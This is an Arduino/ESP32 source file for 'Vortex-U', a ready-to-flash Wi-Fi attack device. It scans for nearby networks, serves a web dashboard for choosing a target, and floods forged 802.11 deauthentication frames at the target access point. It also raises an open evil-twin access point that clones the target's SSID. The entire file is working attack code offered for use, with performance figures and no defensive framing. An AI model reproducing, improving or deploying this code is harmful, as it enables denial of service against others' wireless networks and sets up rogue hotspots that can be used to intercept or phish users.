/**
 * Project: Vortex-U v1.0.0
 * Developer: Cristian Dave Ordoñez
 * License: MIT
 * * Performance Specs:
 * - 80MHz:  ~8,212 PPS
 * - 160MHz: ~8,945 PPS (+8.9%)
 * - 240MHz: ~9,238 PPS (+12.5%)
 */

#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <ArduinoJson.h>
#include <esp_wifi.h>
#include <nvs_flash.h>
#include <vector>

// --- Configuration ---
const char* AP_SSID = "Vortex-U";
WebServer server(80);

// --- State Variables ---
uint8_t targetAP_MAC[6];
String targetSSID = "";
int targetChannel = 1;
volatile bool isAttacking = false;
volatile uint32_t total_sent = 0;

// --- 802.11 Deauth Frame Template ---
uint8_t deauthPacket[26] = {
    0xC0, 0x00, 0x3A, 0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x01, 0x00 
};

// --- Core 0: Vortex Injection Engine ---
void core0Attack(void * pvParameters) {
  uint16_t seq_num = 0;
  for(;;) {
    if(isAttacking) {
      // Removed redundant `esp_wifi_set_promiscuous` and `esp_wifi_set_channel`
      // from the hot loop. These are set before `isAttacking` becomes true and don't
      // need to be repeatedly called, saving RF/driver overhead.

      // High-velocity burst sequence
      for(int i = 0; i < 256; i++) {
        deauthPacket[22] = (seq_num << 4) & 0xFF;
        deauthPacket[23] = (seq_num >> 4) & 0xFF;
        if(++seq_num > 0xFFF) seq_num = 0;

        total_sent++; 
        esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, 26, false);
        delayMicroseconds(100); 
      }
      vTaskDelay(1 / portTICK_PERIOD_MS); // Yield to OS to prevent WDT reset
    } else {
      vTaskDelay(100 / portTICK_PERIOD_MS);
    }
  }
}

// --- WebUI Dashboard ---
const char index_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html><html><head><title>Vortex-U</title>
<style>body{background:#0d0d0d;color:#00ff41;font-family:monospace;padding:20px;}
button{background:#00ff41;color:#000;border:none;padding:12px;width:100%;cursor:pointer;font-weight:bold;margin-bottom:10px;}
select{background:#222;color:#00ff41;border:1px solid #00ff41;padding:10px;width:100%;margin-bottom:15px;}
table{width:100%;border-collapse:collapse;}th,td{border:1px solid #333;padding:8px;text-align:left;}
.selected{background:#004400;color:#fff;}</style></head>
<body><h2>VORTEX-U: COMMAND CONSOLE</h2>
<label>RADIO POWER MODE:</label>
<select id="pwr"><option value="80" selected>Stability (80MHz)</option><option value="160">Balanced (160MHz)</option><option value="240">Extreme (240MHz)</option></select>
<button id="scanBtn" onclick="scan()">SCAN FOR NETWORKS</button>
<table id="tbl"><thead><tr><th>SSID</th><th>BSSID</th><th>CH</th></tr></thead><tbody id="list"></tbody></table>
<div id="ctrl" style="display:none;margin-top:20px;"><button id="btn" style="background:#f00;color:#fff" onclick="toggleAttack()">START HYBRID ATTACK</button></div>
<script>
let selM="", selC=1, selS="";
async function scan(){
  document.getElementById('scanBtn').innerText = "SCANNING...";
  await fetch('/api/scan');
  let att = 0;
  const poll = setInterval(async () => {
    const r = await fetch('/api/data');
    const d = await r.json();
    if(d.length > 0 || ++att > 15) { clearInterval(poll); render(d); }
  }, 1000);
}
function render(d){
  let h = d.length ? "" : "<tr><td colspan='3'>No data.</td></tr>";
  d.forEach(ap=>{ h+=`<tr onclick="sel('${ap.bssid}',${ap.ch},'${ap.ssid}',this)"><td>${ap.ssid}</td><td>${ap.bssid}</td><td>${ap.ch}</td></tr>`; });
  document.getElementById('list').innerHTML = h;
  document.getElementById('scanBtn').innerText = "SCAN FOR NETWORKS";
}
function sel(m,c,s,e){document.querySelectorAll('tr').forEach(r=>r.classList.remove('selected'));e.classList.add('selected');selM=m;selC=c;selS=s;document.getElementById('ctrl').style.display="block";}
function toggleAttack(){ 
  const p = document.getElementById('pwr').value;
  fetch(`/api/attack?target=${selM}&ch=${selC}&ssid=${selS}&mhz=${p}`); 
  alert("Hybrid Attack Active."); 
}
</script></body></html>)rawliteral";

void setup() {
  // Initialize NVS for Wi-Fi stack
  esp_err_t ret = nvs_flash_init(); 
  if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
    ESP_ERROR_CHECK(nvs_flash_erase());
    ret = nvs_flash_init();
  }
  ESP_ERROR_CHECK(ret);

  setCpuFrequencyMhz(160); 
  Serial.begin(115200);

  // Setup initial AP interface
  WiFi.mode(WIFI_AP); 
  WiFi.softAP(AP_SSID, "12345678");
  
  // Launch Vortex Engine on Core 0
  xTaskCreatePinnedToCore(core0Attack, "Atk", 4096, NULL, 1, NULL, 0); 

  // --- API Routes ---
  server.on("/", []() { server.send(200, "text/html", index_html); });
  
  server.on("/api/scan", []() { 
    WiFi.mode(WIFI_AP_STA); 
    WiFi.scanNetworks(true, true); 
    server.send(200, "application/json", "{}"); 
  });

  server.on("/api/data", []() {
    int n = WiFi.scanComplete();
    DynamicJsonDocument doc(4096); 
    JsonArray root = doc.to<JsonArray>();
    if (n >= 0) {
      for (int i = 0; i < n; i++) {
        JsonObject o = root.createNestedObject();
        o["ssid"] = WiFi.SSID(i); o["bssid"] = WiFi.BSSIDstr(i); o["ch"] = WiFi.channel(i);
      }
      WiFi.scanDelete(); 
      WiFi.mode(WIFI_AP);
    }
    String res; 
    serializeJson(doc, res); 
    server.send(200, "application/json", res);
  });
  
  server.on("/api/attack", []() {
    targetChannel = server.arg("ch").toInt();
    targetSSID = server.arg("ssid");
    int requestedMhz = server.arg("mhz").toInt();
    String macStr = server.arg("target");
    
    for (int i = 0; i < 6; i++) {
      targetAP_MAC[i] = strtol(macStr.substring(i * 3, i * 3 + 2).c_str(), NULL, 16);
    }
    
    // Inject Target MAC into packet template
    memcpy(&deauthPacket[4], targetAP_MAC, 6);
    memcpy(&deauthPacket[10], targetAP_MAC, 6);
    memcpy(&deauthPacket[16], targetAP_MAC, 6);
    
    server.send(200, "text/plain", "OK");
    delay(100); 

    // --- Deep Hybrid Reset Sequence ---
    Serial.println("\n--- PERFORMING DEEP HYBRID RESET ---");
    isAttacking = false; 
    vTaskDelay(500 / portTICK_PERIOD_MS); 
    
    server.stop();
    WiFi.softAPdisconnect(true);
    esp_wifi_stop();
    esp_wifi_deinit(); 
    delay(1000); 

    setCpuFrequencyMhz(requestedMhz);
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg); 
    
    WiFi.softAP(targetSSID.c_str(), "no_password_needed", targetChannel, 0, 0); 
    
    esp_wifi_start(); 
    esp_wifi_set_mode(WIFI_MODE_APSTA); 
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
    
    total_sent = 0;
    isAttacking = true; 

    Serial.printf("[SYSTEM] Clock set to: %u MHz\n", getCpuFrequencyMhz());
    Serial.printf("[SYSTEM] Hybrid Attack Active on %s (CH %d)\n", targetSSID.c_str(), targetChannel);
  });
  
  server.begin();
  Serial.println("[SYSTEM] Vortex-U Ready.");
}

void loop() {
  if (!isAttacking) server.handleClient();

  // Periodic Telemetry
  static uint32_t lastDbg = 0;
  if(isAttacking && (millis() - lastDbg > 2000)) {
    Serial.printf("[VORTEX] Clock: %u MHz | Sent: %u | Target: %02X:%02X:%02X:%02X:%02X:%02X\n", 
      getCpuFrequencyMhz(), total_sent, targetAP_MAC[0], targetAP_MAC[1], targetAP_MAC[2], targetAP_MAC[3], targetAP_MAC[4], targetAP_MAC[5]);
    Serial.flush();
    lastDbg = millis();
  }
}
